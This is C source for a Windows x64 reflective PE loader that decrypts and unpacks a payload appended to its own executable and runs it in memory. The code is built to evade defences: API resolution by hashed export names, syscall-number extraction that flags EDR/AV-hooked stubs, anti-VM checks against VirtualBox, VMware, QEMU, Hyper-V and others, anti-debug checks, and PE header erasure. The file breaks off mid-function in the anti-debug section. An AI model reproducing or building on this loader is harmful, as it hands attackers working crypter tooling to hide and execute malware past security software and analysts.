/*====================================*/
// [ OWNER ]
//     CREATOR  : Vladislav Khudash
//     AGE      : 18
//     LOCATION : Ukraine
//
// [ PINFO ]
//     DATE     : 27.12.2026
//     PROJECT  : Reflective PE-Loader
//     PLATFORM : WIN64
/*====================================*/




/*
GitHub: https://github.com/vk-candpython/peldr

REQUIREMENTS:
    Compiler : MinGW-w64 (GCC)
    Support  : x86_64 Windows (PE32+)

NOTE:
    (standard PE binaries only; no legacy or non-standard PE fallbacks)
    Read this codebase on its own terms — every unconventional pattern,
    abstraction, and low-level operation is intentional by design.
*/




// https://github.com/vk-candpython/peldr/blob/main/loader.h
#include "loader.h"

#if (!defined(PELDR_X86_64_H))
    #error "peldr: wrong required header (loader.h)."
#endif


/* Compile-time validation of feature flags */

#define FLAG_IS_BOOLEAN_(flg) ASSERT_(                                \
    ((flg) == FALSE) || ((flg) == TRUE),                              \
    "Build flag: "#flg" must be set to either FALSE (0) or TRUE (1)." \
)


FLAG_IS_BOOLEAN_(  USING_DIRECT_SYSCALL    );
FLAG_IS_BOOLEAN_(  USING_ANTI_VM           );
FLAG_IS_BOOLEAN_(  USING_ANTI_DEBUG        );
FLAG_IS_BOOLEAN_(  USING_ERASE_PE_HEADERS  );


#undef FLAG_IS_BOOLEAN_




/* Function pointers resolved from NTDLL exports */

static  NtTerminateProcess_t         G_pNtTerminateProcess = NULL  ; // Safe _exit if unresolved
static  NtClose_t                    G_pNtClose                    ;

static  NtAllocateVirtualMemory_t    G_pNtAllocateVirtualMemory    ;
static  NtProtectVirtualMemory_t     G_pNtProtectVirtualMemory     ;
static  NtFreeVirtualMemory_t        G_pNtFreeVirtualMemory        ;

#if (USING_ANTI_VM)
static  NtOpenKey_t                  G_pNtOpenKey                  ;
static  NtEnumerateKey_t             G_pNtEnumerateKey             ;
#endif /* USING_ANTI_VM */

static  NtOpenFile_t                 G_pNtOpenFile                 ;
static  NtReadFile_t                 G_pNtReadFile                 ;
static  NtQueryInformationFile_t     G_pNtQueryInformationFile     ;

static  NtQueryInformationProcess_t  G_pNtQueryInformationProcess  ;

static  LdrLoadDll_t                 G_pLdrLoadDll                 ;
static  LdrGetProcedureAddress_t     G_pLdrGetProcedureAddress     ;
static  RtlAddFunctionTable_t        G_pRtlAddFunctionTable        ;

/* End of NTDLL function pointers */




#if (USING_DIRECT_SYSCALL)
/* System Service Numbers (SSN) from NTDLL stubs */

static  DWORD  g_ssnNtTerminateProcess         ;
static  DWORD  g_ssnNtClose                    ;

static  DWORD  g_ssnNtAllocateVirtualMemory    ;
static  DWORD  g_ssnNtProtectVirtualMemory     ;
static  DWORD  g_ssnNtFreeVirtualMemory        ;

#if (USING_ANTI_VM)
static  DWORD  g_ssnNtOpenKey                  ;
static  DWORD  g_ssnNtEnumerateKey             ;
#endif /* USING_ANTI_VM */

static  DWORD  g_ssnNtOpenFile                 ;
static  DWORD  g_ssnNtReadFile                 ;
static  DWORD  g_ssnNtQueryInformationFile     ;

static  DWORD  g_ssnNtQueryInformationProcess  ;

/* End of SSN */


/* Extract SSN from canonical Nt* stub prolog */
DEC_FUNC(DWORD) ExtractNtSSN(CONST_PTR(BYTE) pFunc) {
    const UINT32 prolog = *(PUINT32)pFunc;

    /* Hooked stub (EDR/AV) or unsupported NTDLL build */
    IF_UNLIKE (prolog != NTDLL_SYSCALL_STUB_PROLOG)
        return SSN_INVALID;

    /* SSN follows the B8 opcode */
    return *(PDWORD)(pFunc + sizeof(prolog));
}

#define NT_INIT_SSN(name) do {                    \
    g_ssn##name = ExtractNtSSN((PBYTE)G_p##name); \
                                                  \
    IF_UNLIKE (g_ssn##name == SSN_INVALID)        \
        NT_EXIT(STATUS_DATA_ERROR);               \
} while (0)


#else

// ...

#endif /* USING_DIRECT_SYSCALL */




/* Release and nullify a virtual memory buffer */
DEC_FUNC(VOID) FreeNtBuf(PVOID *pBuf) {
    SIZE_T zr = 0;
    G_pNtFreeVirtualMemory(NT_CUR_PROCESS, pBuf, &zr, MEM_RELEASE);

    *pBuf = NULL;
}




/* Calculate case-insensitive string hash */
DEC_FUNC(DWORD) HashStr(PCSTR str8) {
    DWORD hsh = HASH_STR_SEED;
    BYTE  cur;

    WHILE_LIKE (cur = (BYTE)(*str8++)) {
        /* ASCII case-folding */
        cur |= CHAR_CASEFOLD_MASK8(cur); // mask => 0x00 or 0x20

        /* DJB15 iterative hash step */
        hsh = ((hsh << 4) - hsh) + cur;
    }

    return hsh;
}


/* Get NTDLL base address from PEB module list */
DEC_FUNC(HMODULE) GetNtdllAddr(CONST_PTR(MN_PEB) peb) {
    CONST_PTR(LIST_ENTRY) mdl = &peb->Ldr->InMemoryOrderModuleList;

    FOR_LIKE (const LIST_ENTRY *ent = mdl->Flink,
              ent != mdl,  ent = ent->Flink) {
        CONST_PTR(MN_LDR_DATA_TABLE_ENTRY) rc =
            CONTAINING_RECORD(ent, MN_LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);

        CONST_PTR(UNICODE_STRING) pDlNm = &rc->BaseDllName;

        IF_UNLIKE (pDlNm->Length == NTDLL_NAME_SZ) {
            /* Read first 8 bytes of DLL name as hash/integer */
            const UINT64 NmHs = *(PUINT64)pDlNm->Buffer;

            IF_LIKE ((NmHs | ASCII_LOWCASE_MASK64) == NTDLL_NAME_HASH)
                return (HMODULE)rc->DllBase;
        }
    }

    return NULL;
}


/* Resolve NTDLL exports
   and initialize function table */
DEC_FUNC(BOOLEAN) InitNtdllFunctions(
    const HMODULE                         hmd,
    CONST_PTR(IMAGE_DATA_DIRECTORY)       exdr,
    RESTR_PTR(const NT_PFUNC_TABLE) const tab
) {
    const DWORD exBeg = exdr->VirtualAddress,
                exEnd = exBeg + exdr->Size;

    CONST_PTR(IMAGE_EXPORT_DIRECTORY) extb =
        RVA(PIMAGE_EXPORT_DIRECTORY, hmd, exBeg);


    CONST_PTR(DWORD) func = RVA(PDWORD, hmd, extb->AddressOfFunctions   );
    const     DWORD *addr = RVA(PDWORD, hmd, extb->AddressOfNames       );
    const     WORD  *ordd = RVA(PWORD,  hmd, extb->AddressOfNameOrdinals);


    CONST_PTR(DWORD) addrEnd = addr + extb->NumberOfNames;
    BYTE             left    = tab->Size;

    FOR_LIKE (,  left && (addr < addrEnd),  (addr++, ordd++)) {
        CONST_PTR(DWORD) prefAddr = addr + NT_PFUNC_PREFETCH_AHEAD;
        IF_LIKE (prefAddr < addrEnd)
            PREFETCH_(RVA(PCSTR, hmd, *prefAddr), 0, 0); // read-only (non-temporal)

        const DWORD hs = HashStr(RVA(PCSTR, hmd, *addr));

        FOR_LIKE (BYTE j = 0,  j < tab->Size,  j++) {
            IF_UNLIKE (tab->Hash[j] == hs) {
                const DWORD frv = func[*ordd];

                /* Forwarded exports are not supported */
                IF_UNLIKE ((frv >= exBeg) && (frv < exEnd))
                    return FALSE;

                /* Store resolved function address */
                *tab->Func[j] = RVA(PVOID, hmd, frv);
                --left;
                break;
            }
        }
    }

    /* TRUE if all functions resolved */
    return !left;
}


/* Initialize required NTDLL exports from the PEB */
DEC_FUNC(BOOLEAN) InitNtdllApi(CONST_PTR(MN_PEB) peb) {
    const HMODULE hNtdll = GetNtdllAddr(peb);
    IF_UNLIKE (!hNtdll) return FALSE;

    CONST_PTR(IMAGE_NT_HEADERS64) hdNt =
        RVA(PIMAGE_NT_HEADERS64, hNtdll, DOS_LFANEW(hNtdll));

    CONST_PTR(IMAGE_DATA_DIRECTORY) exdr =
        &hdNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];


    const DWORD HashNtFuncs[] = {
        HASH_NtTerminateProcess,
        HASH_NtClose,

        HASH_NtAllocateVirtualMemory,
        HASH_NtProtectVirtualMemory,
        HASH_NtFreeVirtualMemory,

    #if (USING_ANTI_VM)
        HASH_NtOpenKey,
        HASH_NtEnumerateKey,
    #endif /* USING_ANTI_VM */

        HASH_NtOpenFile,
        HASH_NtReadFile,
        HASH_NtQueryInformationFile,

        HASH_NtQueryInformationProcess,

        HASH_LdrLoadDll,
        HASH_LdrGetProcedureAddress,
        HASH_RtlAddFunctionTable
    };

    PVOID *const PtrNtFuncs[] = {
        (PVOID*)&G_pNtTerminateProcess,
        (PVOID*)&G_pNtClose,

        (PVOID*)&G_pNtAllocateVirtualMemory,
        (PVOID*)&G_pNtProtectVirtualMemory,
        (PVOID*)&G_pNtFreeVirtualMemory,

    #if (USING_ANTI_VM)
        (PVOID*)&G_pNtOpenKey,
        (PVOID*)&G_pNtEnumerateKey,
    #endif /* USING_ANTI_VM */

        (PVOID*)&G_pNtOpenFile,
        (PVOID*)&G_pNtReadFile,
        (PVOID*)&G_pNtQueryInformationFile,

        (PVOID*)&G_pNtQueryInformationProcess,

        (PVOID*)&G_pLdrLoadDll,
        (PVOID*)&G_pLdrGetProcedureAddress,
        (PVOID*)&G_pRtlAddFunctionTable
    };


    const NT_PFUNC_TABLE TabNtFuncs = {
        .Size = ARRAY_SIZE(HashNtFuncs),
        .Hash = HashNtFuncs,
        .Func = PtrNtFuncs
    };

    return InitNtdllFunctions(hNtdll, exdr, &TabNtFuncs);
}




/* Universal NT String Initializer
   using compiler type deduction */
#define NT_INIT_STRING(dst, src) do {                          \
    typeof(dst) siDst__ = (dst);                               \
    typeof(src) siSrc__ = (src);                               \
                                                               \
    typeof(siSrc__) siPtr__ = siSrc__;                         \
    WHILE_LIKE (*siPtr__) ++siPtr__;                           \
                                                               \
    const USHORT siLen__ = (USHORT)(                           \
        (SIZE_T)(siPtr__ - siSrc__) * sizeof(*siSrc__));       \
                                                               \
    siDst__->Buffer        = (typeof(siDst__->Buffer))siSrc__; \
    siDst__->Length        = siLen__;                          \
    siDst__->MaximumLength = siLen__ + sizeof(*siSrc__);       \
} while (0)


/* Load a DLL via LdrLoadDll */
DEC_FUNC(HMODULE) LoadDll(PCWSTR name) {
    PVOID          h = NULL;
    UNICODE_STRING s;

    NT_INIT_STRING(&s, name);

    G_pLdrLoadDll(NULL, NULL, &s, &h);
    return (HMODULE)h;
}


/* Resolve exported procedure address */
DEC_FUNC(FARPROC) GetProcedureAddr(
    const HMODULE hmd,
    PCSTR         name,
    const ULONG   ord
) {
    PVOID        pFn = NULL;
    PANSI_STRING pNm = NULL;
    ANSI_STRING  s;

    IF_LIKE (name) {
        NT_INIT_STRING(&s, name);
        pNm = &s;
    }

    G_pLdrGetProcedureAddress(hmd, pNm, ord, &pFn);
    return (FARPROC)pFn;
}




/* Copy PE image data into allocated memory */
DEC_FUNC(VOID) CopyImageData(
    RESTR_PTR(VOID) const         img,
    RESTR_PTR(VOID) const         buf,
    CONST_PTR(IMAGE_NT_HEADERS64) hdNt
) {
    /* Copy PE headers */
    REP_MOVSB(img, buf, hdNt->OptionalHeader.SizeOfHeaders);


    const IMAGE_SECTION_HEADER *sn =
        IMAGE_FIRST_SECTION(hdNt);

    CONST_PTR(IMAGE_SECTION_HEADER) se =
        sn + hdNt->FileHeader.NumberOfSections;

    /* Copy each section */
    FOR_LIKE (,  sn < se,  sn++) {
        const DWORD vrSz = sn->Misc.VirtualSize,
                    rwSz = sn->SizeOfRawData;
        /* Skip sections without file payload */
        IF_UNLIKE (!rwSz) continue;

        const    PVOID  dst = RVA(PVOID, img, sn->VirtualAddress  );
        CONST_PTR(VOID) src = RVA(PVOID, buf, sn->PointerToRawData);
        const    DWORD  sz  = (vrSz)? MIN(vrSz, rwSz) : rwSz;

        /* Copy section data to image */
        REP_MOVSB(dst, src, sz);
    }
}


/* Apply base relocations to the mapped image */
DEC_FUNC(VOID) ApplyImageRelocations(
    const PVOID                        img,
    CONST_PTR(IMAGE_OPTIONAL_HEADER64) hdOpt
) {
    CONST_PTR(IMAGE_DATA_DIRECTORY) ldr =
        &hdOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];

    /* Skip if no base relocation table is present */
    IF_UNLIKE (!ldr->VirtualAddress) return;

    /* Relocation delta actual
       load address offset from ImageBase */
    const ULONGLONG dlt = (ULONGLONG)img - hdOpt->ImageBase;
    IF_UNLIKE (!dlt) return;


    const IMAGE_BASE_RELOCATION *rl =
        RVA(PIMAGE_BASE_RELOCATION, img, ldr->VirtualAddress);

    CONST_PTR(IMAGE_BASE_RELOCATION) rlEnd =
        RVA(PIMAGE_BASE_RELOCATION, rl, ldr->Size);

    /* Process each relocation block */
    WHILE_LIKE ((rl < rlEnd) && rl->SizeOfBlock) {
        const     WORD *it    = (PWORD)(rl + 1);
        CONST_PTR(WORD) itEnd = it + RELOC_ENTRY_COUNT(rl);
        const    PBYTE  blkVA = RVA(PBYTE, img, rl->VirtualAddress);

        /* Apply all fixups in this block */
        FOR_LIKE (,  it < itEnd,  it++) {
            const WORD ent = *it;

            IF_LIKE (RELOC_IS_DIR64(ent)) {
                const DWORD ofs = RELOC_BLOCK_OFFSET(ent);
                *(PULONGLONG)(blkVA + ofs) += dlt;
            }
        }

        /* Advance to next relocation block */
        rl = RVA(PIMAGE_BASE_RELOCATION, rl, rl->SizeOfBlock);
    }
}


/* Initialize security cookie from load config */
DEC_FUNC(VOID) InitImageSecurityCookie(
    const PVOID                        img,
    CONST_PTR(IMAGE_OPTIONAL_HEADER64) hdOpt
) {
    CONST_PTR(IMAGE_DATA_DIRECTORY) lcd =
        &hdOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];

    /* No load config to process */
    IF_UNLIKE (!lcd->VirtualAddress) return;


    CONST_PTR(IMAGE_LOAD_CONFIG_DIRECTORY64) lc =
        RVA(PIMAGE_LOAD_CONFIG_DIRECTORY64, img, lcd->VirtualAddress);

    IF_LIKE (lc->SecurityCookie) {
        const PULONGLONG ckAdr = (PULONGLONG)lc->SecurityCookie;
        *ckAdr = GS_INIT_COOKIE64(img);
    }
}


/* Register exception handlers for the mapped image */
DEC_FUNC(BOOLEAN) InitImageExceptionTable(
    const PVOID                        img,
    CONST_PTR(IMAGE_OPTIONAL_HEADER64) hdOpt
) {
    CONST_PTR(IMAGE_DATA_DIRECTORY) ldr =
        &hdOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];

    /* No exception directory to register */
    IF_UNLIKE (!ldr->VirtualAddress) return TRUE;

    return G_pRtlAddFunctionTable(
        RVA(PRUNTIME_FUNCTION, img, ldr->VirtualAddress),
        (ULONG)(ldr->Size / sizeof(RUNTIME_FUNCTION)),
        (ULONG64)img
    );
}


/* Resolve imports for the mapped image */
DEC_FUNC(BOOLEAN) ProcessImageImports(
    const PVOID                        img,
    CONST_PTR(IMAGE_OPTIONAL_HEADER64) hdOpt
) {
    CONST_PTR(IMAGE_DATA_DIRECTORY) imdr =
        &hdOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];

    /* No imports to process */
    IF_UNLIKE (!imdr->VirtualAddress) return TRUE;

    const IMAGE_IMPORT_DESCRIPTOR *ids =
        RVA(PIMAGE_IMPORT_DESCRIPTOR, img, imdr->VirtualAddress);


    WCHAR DEC_ALIGN_BUF libName[MAX_NAME_LEN];

    FOR_LIKE (,  ids->Name,  ids++) {
        CONVERT_BYTE_TO_WCHAR(libName, RVA(PBYTE, img, ids->Name));

        const HMODULE hLib = LoadDll((PCWSTR)libName);
        IF_UNLIKE (!hLib) return FALSE;

        const DWORD iltRva = ids->OriginalFirstThunk;


        IMAGE_THUNK_DATA64
            *tnk = RVA(PIMAGE_THUNK_DATA64, img, ids->FirstThunk);

        const IMAGE_THUNK_DATA64
            *otk = (iltRva)? RVA(PIMAGE_THUNK_DATA64, img, iltRva) : tnk;

        /* Resolve each import thunk pair */
        FOR_LIKE (,  otk->u1.AddressOfData,  (tnk++, otk++)) {
            PCSTR fNam = NULL;
            ULONG fOrd = 0;

            /* Resolve by ordinal */
            IF_UNLIKE (otk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                fOrd = (ULONG)((UINT16)otk->u1.Ordinal);
            }
            /* Resolve by name */
            else {
                CONST_PTR(IMAGE_IMPORT_BY_NAME) imNm =
                    RVA(PIMAGE_IMPORT_BY_NAME, img, otk->u1.AddressOfData);
                fNam = (PCSTR)imNm->Name;
            }

            const FARPROC fAdr = GetProcedureAddr(hLib, fNam, fOrd);
            IF_UNLIKE (!fAdr) return FALSE;

            /* Commit resolved address to IAT */
            tnk->u1.Function = (ULONGLONG)fAdr;
        }
    }

    /* All import descriptors and thunks resolved */
    return TRUE;
}


/* Set memory protection for image sections */
DEC_FUNC(BOOLEAN) SetImageSectionsPermission(
    const PVOID                   img,
    CONST_PTR(IMAGE_NT_HEADERS64) hdNt
) {
{//* Protect PE headers as read-only
    PVOID  hdAdr = img;
    SIZE_T hdSz  = (SIZE_T)hdNt->OptionalHeader.SizeOfHeaders;
    ULONG  hdOlp;

    IF_NTFAIL (G_pNtProtectVirtualMemory(NT_CUR_PROCESS,
        &hdAdr, &hdSz, PAGE_READONLY, &hdOlp)
    ) return FALSE;
}//* PE headers


    const IMAGE_SECTION_HEADER *scCur =
        IMAGE_FIRST_SECTION(hdNt);

    CONST_PTR(IMAGE_SECTION_HEADER) scEnd =
        scCur + hdNt->FileHeader.NumberOfSections;

    /* Apply protection to each section */
    FOR_LIKE (,  scCur < scEnd,  scCur++) {
        const DWORD vrSz = scCur->Misc.VirtualSize,
                    rwSz = scCur->SizeOfRawData;

        PVOID  adr = RVA(PVOID, img, scCur->VirtualAddress);
        SIZE_T vsz = (SIZE_T)((vrSz)? vrSz : rwSz);
        ULONG  prot, olp;


        const BYTE idx = (BYTE)SEC_PROT_IDX(scCur->Characteristics);

        switch (idx) {
            case SEC_PROT_NONE : prot = PAGE_NOACCESS          ; break;
            case SEC_PROT_X    : prot = PAGE_EXECUTE           ; break;
            case SEC_PROT_R    : prot = PAGE_READONLY          ; break;
            case SEC_PROT_RX   : prot = PAGE_EXECUTE_READ      ; break;
            case SEC_PROT_RW   : prot = PAGE_READWRITE         ; break;
            case SEC_PROT_RWX  : prot = PAGE_EXECUTE_READWRITE ; break;

            /* Non-standard protection index */
            default: return FALSE;
        }

        IF_NTFAIL (G_pNtProtectVirtualMemory(NT_CUR_PROCESS,
            &adr, &vsz, prot, &olp)
        ) return FALSE;
    }

    /* All permissions applied */
    return TRUE;
}


/* Execute TLS callbacks from PE image */
DEC_FUNC(VOID) ExecuteImageTLS(
    const PVOID                        img,
    CONST_PTR(IMAGE_OPTIONAL_HEADER64) hdOpt
) {
    CONST_PTR(IMAGE_DATA_DIRECTORY) tdr =
        &hdOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];

    /* Skip if TLS directory is missing */
    IF_UNLIKE (!tdr->VirtualAddress) return;

    CONST_PTR(IMAGE_TLS_DIRECTORY64) tls =
        RVA(PIMAGE_TLS_DIRECTORY64, img, tdr->VirtualAddress);

    /* Skip if no TLS callback array is registered */
    IF_UNLIKE (!tls->AddressOfCallBacks) return;


    PIMAGE_TLS_CALLBACK *fcb =
        (PIMAGE_TLS_CALLBACK*)tls->AddressOfCallBacks;

    /* Invoke each callback */
    WHILE_LIKE (*fcb) (*fcb++)(img, DLL_PROCESS_ATTACH, NULL);
}




/* Stateful byte mixing (keyed XOR + rotation + state update) */
#define DEC_BYTE(b, idx, stt, key, msk) ({               \
    const UINT32 _j   =  (*(idx))++;                     \
    const BYTE   _s   =  *(stt);                         \
                                                         \
    const BYTE   _k1  =  (key)[ _j       & (msk)];       \
    const BYTE   _k2  =  (key)[(_j >> 3) & (msk)];       \
                                                         \
    const BYTE   _y   =  ((_k1 << 1) | (     _k2 >> 7))  \
                      ^  ((BYTE)(_j) ^ (BYTE)(_j >> 8)); \
    const BYTE   _m   =  _y ^ (_y >> 4);                 \
                                                         \
    const BYTE   _v   =  ((b) ^ _m) - (_s ^ _k1);        \
    const BYTE   _r   =  ROTR8(_v, 3);                   \
                                                         \
    *(stt)            =  (_r + _k2) ^ (_s >> 1);         \
                                                         \
    /* Return decrypt byte */                            \
    _r;                                                  \
})


/* Decode encrypted RLE-compressed data */
DEC_FUNC(VOID) UnPackData(
    RESTR_PTR(      BYTE)       dst, const UINT32 dstSz,
    RESTR_PTR(const BYTE)       src, const UINT32 srcSz,
    RESTR_PTR(const BYTE) const key, const BYTE   msk
) {
    UINT32 idx = 0;
    BYTE   stt = *key;

    CONST_PTR(BYTE) dstEnd = dst + dstSz;
    CONST_PTR(BYTE) srcEnd = src + srcSz;


    WHILE_LIKE ((dst < dstEnd) && (src < srcEnd)) {
        PREFETCH_(dst + L1_CACHE_LINE_SIZE, 1, 3); // write-intent (high)
        PREFETCH_(src + L1_CACHE_LINE_SIZE, 0, 3); // read-only (high)

        const BYTE c = DEC_BYTE(*src++, &idx, &stt, key, msk);

        IF_UNLIKE (c & RLE_FLG_RUN) {
            IF_UNLIKE (src >= srcEnd) return;

            const BYTE v = DEC_BYTE(*src++, &idx, &stt, key, msk);
            BYTE       l = c & RLE_MAX_RUN;

            WHILE_LIKE (l--) *dst++ = v;
        }
        else {
            IF_UNLIKE (c > (srcEnd - src)) return;

            BYTE l = c;

            WHILE_LIKE (l--) *dst++ = DEC_BYTE(*src++, &idx, &stt, key, msk);
        }
    }
}




/* Extracts the appended payload overlay
   from the current process image file */
DEC_FUNC(PBYTE) ReadOverLay(VOID) {
    /* Initialize with size marker length
       for the initial read */
    UINT32 tlLn = DAT_LEN_SZ;

    PVOID  dtBuf = NULL;
    HANDLE hFile = NULL;

    BYTE DEC_ALIGN_BUF pthBuf[MAX_PATH_LEN
        + sizeof(UNICODE_STRING)];
    ULONG pthBln;


    /* Retrieve the native NT path
       of the current executable */
    IF_NTFAIL (G_pNtQueryInformationProcess(
        NT_CUR_PROCESS, ProcessImageFileName,
        pthBuf, sizeof(pthBuf), &pthBln
    )) goto LB_ret;

    PUNICODE_STRING fPath = (PUNICODE_STRING)pthBuf;


    IO_STATUS_BLOCK           io;
    FILE_STANDARD_INFORMATION fsi;
    OBJECT_ATTRIBUTES         attr = DEC_OBJATTR_CASE_INSENSITIVE(fPath);

    IF_UNLIKE (
        NT_FAIL(G_pNtOpenFile(
            &hFile, FILE_READ_DATA|SYNCHRONIZE,
            &attr, &io, FILE_SHARE_READ,
            FILE_SYNCHRONOUS_IO_NONALERT|FILE_NON_DIRECTORY_FILE
        ))
    ||
        NT_FAIL(G_pNtQueryInformationFile(
            hFile, &io, &fsi, sizeof(fsi),
            FileStandardInformation
        ))
    ) goto LB_ret;

    UINT32 fSz = (UINT32)fsi.EndOfFile.QuadPart;


    /* Calculate file offset
       to the beginning of the encrypted data */
    LARGE_INTEGER offS = {.QuadPart = (LONGLONG)(fSz - tlLn)};

    /* Read overlay data length directly
       into the length variable */
    IF_NTFAIL (G_pNtReadFile(
        hFile,
        NULL, NULL, NULL,
        &io, &tlLn, tlLn, &offS,
        NULL
    )) goto LB_ret;


    /* Account for the size marker itself
       and verify bounds */
    tlLn += DAT_LEN_SZ;
    IF_UNLIKE (tlLn > fSz) goto LB_ret;


    /* Allocate virtual memory buffer
       to hold the complete overlay structure */
    SIZE_T dtBufSz = (SIZE_T)tlLn;

    IF_NTFAIL (G_pNtAllocateVirtualMemory(
        NT_CUR_PROCESS, &dtBuf, 0, &dtBufSz,
        NT_ALLOC_FLG, PAGE_READWRITE
    )) goto LB_ret;

    /* Store overlay size at buffer start
       for unpacker parsing */
    *(PUINT32)dtBuf = tlLn;


    /* Reset the file offset
       to the beginning of the complete overlay data */
    offS.QuadPart = (LONGLONG)(fSz - tlLn);

    /* Read the remainder of the payload from disk,
       skipping the total length header slot */
    IF_NTFAIL (G_pNtReadFile(
        hFile,
        NULL, NULL, NULL,
        &io, (PBYTE)dtBuf + DAT_LEN_SZ,
        (ULONG)(tlLn - DAT_LEN_SZ), &offS,
        NULL
    )) FreeNtBuf(&dtBuf); // dtBuf is assigned NULL

LB_ret:
    IF_LIKE (hFile) G_pNtClose(hFile);
    return (PBYTE)dtBuf;
}




#if (USING_ANTI_VM)
/* Registry subkey enumeration code-generator.
   Opens key, loops subkeys into OutBufName (via NtEnumerateKey).
   Emits an open for-loop — caller writes body + closing brace.
   Goto LabelName if NtOpenKey fails (assume VM). */
#define FOR_ENUM_REG_(                                         \
    FuncPathInit, PathLen, PathLenChars,                       \
    OutHandleName, OutBufName,                                 \
    LabelName                                                  \
)                                                              \
WCHAR DEC_ALIGN_BUF frPathBuf__[PathLen];                      \
FuncPathInit(frPathBuf__);                                     \
                                                               \
UNICODE_STRING frRegPath__ = {                                 \
    .Length        = (USHORT)((PathLenChars) * sizeof(WCHAR)), \
    .MaximumLength = (USHORT)((PathLen)      * sizeof(WCHAR)), \
    .Buffer        = (PWSTR)frPathBuf__                        \
};                                                             \
OBJECT_ATTRIBUTES frRegAttr__ =                                \
    DEC_OBJATTR_CASE_INSENSITIVE(&frRegPath__);                \
                                                               \
HANDLE OutHandleName = NULL;                                   \
IF_NTFAIL (G_pNtOpenKey(&OutHandleName,                        \
    KEY_ENUMERATE_SUB_KEYS, &frRegAttr__)                      \
) goto LabelName;                                              \
                                                               \
BYTE DEC_ALIGN_BUF frEnBuf__[MAX_NAME_LEN                      \
    + sizeof(KEY_BASIC_INFORMATION)];                          \
ULONG frEnBufLen__;                                            \
                                                               \
CONST_PTR(KEY_BASIC_INFORMATION) OutBufName =                  \
    (PKEY_BASIC_INFORMATION)frEnBuf__;                         \
                                                               \
FOR_LIKE (                                                     \
    ULONG frEnIdx__ = 0,                                       \
    !NT_FAIL(G_pNtEnumerateKey(                                \
        OutHandleName, frEnIdx__,                              \
        KeyBasicInformation,                                   \
        frEnBuf__, sizeof(frEnBuf__), &frEnBufLen__            \
    )),                                                        \
    frEnIdx__++                                                \
)


/* Anti-VM Engine:
   Returns TRUE if virtual machine is DETECTED */
DEC_FUNC(BOOLEAN) AntiVmStage(const BYTE stage) {
    IF_LIKE (stage == AVM_STAGE_CPUID) {//* CPUID
        return CPUID_HYPERVISOR();
    }//* CPUID

    else IF_LIKE (stage == AVM_STAGE_ACPIOEM) {//* ACPIOEM
        BOOLEAN is_VM = TRUE;

        FOR_ENUM_REG_(
            ACPI_INIT_REG_PATH, ACPI_REG_PATH_LEN, ACPI_REG_CHARS_PATH_LEN,
            hAcpi, pKey,
            LB_acpi_ret
        ) {
            IF_LIKE (pKey->NameLength >= ACPI_ID_MIN_SZ) {
                const UINT64 oemID =
                    (*(PUINT64)pKey->Name) | ASCII_LOWCASE_MASK64;

                switch (oemID) {
                    case ACPI_OEM_VBOX   :
                    case ACPI_OEM_QEMU   :
                    case ACPI_OEM_PRLS   :
                    case ACPI_OEM_BOCHS  :
                    case ACPI_OEM_PTLTD  :
                    case ACPI_OEM_BHYVE  :
                    case ACPI_OEM_VRTUAL :
                    case ACPI_OEM_VMWARE :
                    /* ACPI VM OEM is detected */
                        goto LB_acpi_ret;
                }
            }
        }

        /* No ACPI VM OEM found */
        is_VM = FALSE;

        LB_acpi_ret:
            IF_LIKE (hAcpi) G_pNtClose(hAcpi);
            return is_VM;
    }//* ACPIOEM

    else IF_LIKE (stage == AVM_STAGE_PCIVEN) {//* PCIVEN
        BOOLEAN is_VM = TRUE;

        FOR_ENUM_REG_ (
            PCI_INIT_REG_PATH, PCI_REG_PATH_LEN, PCI_REG_CHARS_PATH_LEN,
            hPci, pKey,
            LB_pci_ret
        ) {
            IF_LIKE (pKey->NameLength >= PCI_ID_MIN_SZ) {
                const UINT64 venID = (*(PUINT64)(
                    pKey->Name + PCI_SIG_OFFSET_CHARS
                )) | ASCII_LOWCASE_MASK64;

                switch (venID) {
                    case PCI_VENID_VBOX      :
                    case PCI_VENID_VMWARE    :
                    case PCI_VENID_QEMU      :
                    case PCI_VENID_QEMU_BRG  :
                    case PCI_VENID_QEMU_VGA  :
                    case PCI_VENID_XEN       :
                    case PCI_VENID_HYPER_V   :
                    case PCI_VENID_PARALLELS :
                    /* PCI VM vendor is detected */
                        goto LB_pci_ret;
                }
            }
        }

        /* No PCI VM vendor found */
        is_VM = FALSE;

        LB_pci_ret:
            IF_LIKE (hPci) G_pNtClose(hPci);
            return is_VM;
    }//* PCIVEN

    /* Unknown stage interpreted as anomaly */
    return TRUE;
}
#undef FOR_ENUM_REG_
#endif /* USING_ANTI_VM */


#if (USING_ANTI_DEBUG)
/* Anti-Debug Engine:
   Returns TRUE if debug/anomaly is DETECTED */
DEC_FUNC(BOOLEAN) AntiDebugStage(
    const BYTE        stage,
    CONST_PTR(MN_PEB) peb,
    const PVOID       img
) {
    IF_LIKE (stage == ADB_STAGE_PREAPI) {//* PREAPI
        return *(volatile BOOLEAN*)VA_KUSER_KD_DEBUGGER_ENABLED
            || peb->BeingDebugged;
    }//* PREAPI

    else IF_LIKE (stage == ADB_STAGE_NTAPI) {//* NTAPI
        /* Assume Debugger if cannot be queried */
        HANDLE dbg = NT_CUR_PROCESS;

        PROCESS_BASIC_INFORMATION pbi;
        G_pNtQueryInformationProcess(
            dbg, ProcessBasicInformation,
            &pbi, sizeof(pbi), NULL
        );
        IF_UNLIKE ((PVOID)pbi.PebBaseAddress != (PVOID)peb)
            goto LB_nt_ret;


        G_pNtQueryInformationProcess(
            dbg, ProcessDebugPort,
            &dbg, sizeof(dbg), NULL
        );
        IF_UNLIKE (dbg) goto LB_nt_ret;


        dbg = NT_CUR_PROCESS;

        IF_LIKE (G_pNtQueryInformationProcess(
            dbg, ProcessDebugObjectHandle,
            &dbg, sizeof(dbg), NULL
        ) == STATUS_PORT_NOT_SET) dbg = NULL;

        LB_nt_ret: return !!dbg; // Debugging if dbg != 0
    }//* NTAPI

    else IF_LIKE (stage == ADB_STAGE_GUARD) {//* GUARD
        PVOID  gAdr = img;
        SIZE_T gSz  = PAGE_GUARD_SIZE;
        ULONG  gOlp;

        return NT_FAIL(G_pNtProtectVirtualMemory(
